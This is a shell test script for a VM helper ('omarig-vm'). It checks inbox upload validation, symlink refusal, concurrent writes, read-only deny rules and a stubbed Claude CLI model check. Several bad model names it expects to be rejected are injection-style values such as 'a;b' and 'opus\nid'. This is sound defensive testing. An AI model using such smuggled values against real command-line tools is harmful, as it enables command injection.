asum=$(printf 'a' | sha256sum | cut -d' ' -f1)
for hd in 'put\texample-team\t61\t1\t%s\tx\n' 'put\texample-team\tzz\t1\t%s\n' 'put\texample-team\t6A\t1\t%s\n' \
  'put\texample-team\t61\t+1\t%s\n' 'put\texample-team\t61\t01\t%s\n' 'put\t-team\t61\t1\t%s\n' 'PUT\texample-team\t61\t1\t%s\n'; do
  # shellcheck disable=SC2059 # the header pattern is the case
  printf "$hd" "$asum" >"$WORK/put-in"; printf a >>"$WORK/put-in"
  h put <"$WORK/put-in"
  expect "put, the header '${hd:0:30}': refused" '^exit=64$'
done
printf 'put\texample-team\t%s\t1\t%s\n' "$(printf '61%.0s' $(seq 1 350))" "$asum" >"$WORK/put-in"
h put <"$WORK/put-in"
expect "put, a header over 700 bytes: refused" '^exit=64$'
hput 'big.bin' "$WORK/put.txt" 104857601
expect "put, over the limit by its header: refused" '^exit=1$'
expect "put, over the limit: the limit named" 'over 104857600 bytes'
expect "put, refused headers: nothing stored" '^0$' <(inbox_ls | wc -l)
hput 'n.md' "$WORK/put.txt" '' '' no-such-team
expect "put, a team that is no rig: exit 3" '^exit=3$'
# No query tells the host which VM has a team: put goes to the VM the user chose (A44).
h --api 1 inbox example-team
expect "no inbox query: usage" '^exit=64$'
rm -rf "$WORK/home/work/inbox"; mkdir -p "$WORK/home/work/elsewhere"; ln -s "$WORK/home/work/elsewhere" "$WORK/home/work/inbox"
hput 'n.md' "$WORK/put.txt"
expect "put, a link where the inbox goes: refused" '^exit=1$'
expect "put, a link: nothing written behind it" '^0$' <(find "$WORK/home/work/elsewhere" -mindepth 1 | wc -l)
rm "$WORK/home/work/inbox"; mkdir -p "$WORK/home/work/inbox"; : >"$IB"
hput 'n.md' "$WORK/put.txt"
expect "put, a file where the inbox goes: refused" '^exit=1$'
rm -f "$IB"
set_manifest 'data.pop("team_home"); data.pop("repo_dirs", None); [r.pop("seat_access", None) for r in data["rigs"]]'
hput 'n.md' "$WORK/put.txt"
expect "put, a rig without team_home: exit 4" '^exit=4$'
rm -f "$WORK/home/rigs/rigs.yaml"
hput 'n.md' "$WORK/put.txt"
expect "put, no rigs.yaml: exit 5" '^exit=5$'
# Four puts of one name at once: every one stored, under its own name.
th_team
printf 'one\n' >"$WORK/put1.txt"; printf 'two\n' >"$WORK/put2.txt"
hput 'race.md' "$WORK/put1.txt"
for i in 1 2 3 4; do
  f="$WORK/put$((i % 2 + 1)).txt"
  { printf 'put\texample-team\t%s\t4\t%s\n' "$(hexof race.md)" "$(sha256sum "$f" | cut -d' ' -f1)"; cat "$f"; } \
    | HOME="$WORK/home" python3 -I "$WORK/opt/omarig-vm" put >/dev/null 2>&1 &
done
wait
expect "put, four racing writers of one name: five files, none lost" '^5$' <(inbox_ls | grep -c '^race')
expect "put, racing writers: no .put- file left" '^0$' <(inbox_ls | grep -c '^\.put-')
# The grant: rigs up gives the rig its inbox to read (team_home_shared), that rig only.
th_team
set_manifest '[r.pop("seat_access", None) for r in data["rigs"]]'
h rigs-up
expect "rigs up: the inbox made, owner only" '^700$' <(stat -c %a "$IB")
expect "rigs up: the inbox read-only for every seat" '^4$' <(deny_rules | grep -c "Edit(/$RH/work/inbox/example-team/\*\*)")
expect "team_home_shared: the inbox of that rig only, to read" "^\[\{'path': '/h/inbox/a', 'access': 'read', 'docs': False\}\]$" \
  <(python3 -I -c 'import importlib.machinery, sys; m = importlib.machinery.SourceFileLoader("ovm", sys.argv[1]).load_module(); print(m.team_home_shared("/h", [], [], "a"))' "$WORK/opt/omarig-vm")
# The host's name rules and the VM's agree on one list (tests/py.sh holds lib/py/put_name.py to it too).
expect "put_name_error: the VM's rules and the host's agree" '^ok$' \
  <(python3 -I "$REPO_ROOT/tests/put-names.py" "$WORK/opt/omarig-vm" "$REPO_ROOT/lib/py/put_name.py")

echo "model-check and auth-check (OMARIG-115, A46: a stubbed claude)"
# The stub logs its arguments, one per line, the token it got and its folder; $MC/mode says how it answers.
MC="$WORK/mc"
mkdir -p "$MC/bin" "$MC/home/.config/omarig"
echo 'CLAUDE_CODE_OAUTH_TOKEN=tok-test-1' >"$MC/home/.config/omarig/claude.env"
cat >"$MC/bin/claude" <<'STUB'
#!/bin/sh
printf '%s\n' "$@" >"$MC_DIR/args"
printf '%s\n' "${CLAUDE_CODE_OAUTH_TOKEN:-none}" >"$MC_DIR/token"
pwd >"$MC_DIR/cwd"
case "$(cat "$MC_DIR/mode")" in
  works) echo '{"type":"result","subtype":"success","is_error":false,"result":"THE-ANSWER"}' ;;
  is-error) echo '{"type":"result","subtype":"success","is_error":true,"result":"Not logged in"}' ;;
  exit1) echo '{"is_error":true,"result":"There is an issue with the selected model"}'; exit 1 ;;
  stderr) echo "first line" >&2; echo "last line" >&2; exit 1 ;;
  silent) exit 7 ;;
  text) echo "Not JSON" ;;
  list) echo '[1]' ;;
  empty) echo '{}' ;;
  long) printf '{"is_error":true,"result":"\\u001b[31ma\\nb%s"}' "$(head -c 300 /dev/zero | tr '\0' x)" ;;
  hang) exec sleep 30 ;;
  pong) echo pong ;;
esac
STUB
chmod +x "$MC/bin/claude"
# mc <mode> <args…>: omarig-vm with the stub in that mode; output in $OUT (with exit=)
mc() {
  echo "$1" >"$MC/mode"; shift
  rm -f "$MC/args" "$MC/token"
  env -u CLAUDE_CODE_OAUTH_TOKEN HOME="$MC/home" MC_DIR="$MC" PATH="${MC_PATH:-$MC/bin:$PATH}" \
    OMARIG_MODEL_CHECK_SECONDS="${MC_SECONDS:-20}" python3 -I "$REPO_ROOT/vm/omarig-vm" "$@" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
}
# all: $OUT as one line
all() { tr '\n' '|' <"$OUT"; echo; }
mc works model-check 'opus[1m]'
expect "works: one word, exit 0, Claude's answer not printed" '^works\|exit=0\|$' <(all)
expect "works: the exact arguments" '^-p\|--model\|opus\[1m\]\|--output-format\|json\|--no-session-persistence\|--max-turns\|1\|ok\|$' <(tr '\n' '|' <"$MC/args"; echo)
expect "works: with the stored token" '^tok-test-1$' "$MC/token"
expect "works: in auth-check's folder" '/\.cache/omarig/auth-check$' "$MC/cwd"
mc is-error model-check opus
expect "is_error with exit 0: failed, with the result text" '^failed\|Not logged in\|exit=1\|$' <(all)
mc exit1 model-check nope
expect "a non-zero exit: failed, with the result text" '^failed\|There is an issue with the selected model\|exit=1\|$' <(all)
mc stderr model-check opus
expect "no JSON, an error text: its last line" '^failed\|last line\|exit=1\|$' <(all)
mc silent model-check opus
expect "nothing printed: the exit status" '^failed\|exit 7\|exit=1\|$' <(all)
mc text model-check opus
expect "an answer that is not JSON: failed, not printed" '^failed\|exit 0\|exit=1\|$' <(all)
mc list model-check opus
expect "JSON that is no object: failed" '^failed\|exit 0\|exit=1\|$' <(all)
mc empty model-check opus
expect "an object that is no result message: failed" '^failed\|exit 0\|exit=1\|$' <(all)
mc long model-check opus
expect "a long reason: one line, printable, cut at 200" '^failed\|\[31ma bx{193}\|exit=1\|$' <(all)
MC_SECONDS=1 mc hang model-check opus
expect "no answer in time: timeout" '^timeout\|exit=1\|$' <(all)
mkdir -p "$MC/none"; ln -sf "$(command -v python3)" "$MC/none/python3"
MC_PATH="$MC/none" mc works model-check opus
expect "no claude: no-claude" '^no-claude\|exit=1\|$' <(all)
for bad in '' -x 'a;b' 'a b' $'opus\nid' "$(head -c 101 /dev/zero | tr '\0' a)"; do
  mc works model-check "$bad"
  expect "a bad model ($(printf '%.20q' "$bad")): usage, exit 2" 'usage: omarig-vm model-check <model>\|exit=2\|$' <(all)
  if [ ! -e "$MC/args" ]; then PASS=$((PASS + 1)); echo "  ok    a bad model: claude not called"
  else FAIL=$((FAIL + 1)); echo "  FAIL  a bad model: claude not called"; fi
done
mc works model-check
expect "no model: usage, exit 2" 'exit=2\|$' <(all)
mc works model-check opus extra
expect "two arguments: usage, exit 2" 'exit=2\|$' <(all)
mc pong auth-check
expect "auth-check after sharing the call: as before" '^ok: Claude Code responds ' "$OUT"
expect "auth-check: its arguments as before" '^-p\|Reply with only: pong\|--max-turns\|1\|$' <(tr '\n' '|' <"$MC/args"; echo)
expect_not "the token is never printed" 'tok-test-1' "$OUT"

echo "The host's git config (OMARIG-95)"
expect "git is sandboxed" '^sandboxed$' <(git_sandbox)
expect "the host's git config is unchanged" '^same$' <([ "$(host_git_state)" = "$HOST_GIT_BEFORE" ] && echo same)

echo
echo "vm-helper: $PASS ok, $FAIL failed"
[ "$FAIL" = 0 ]
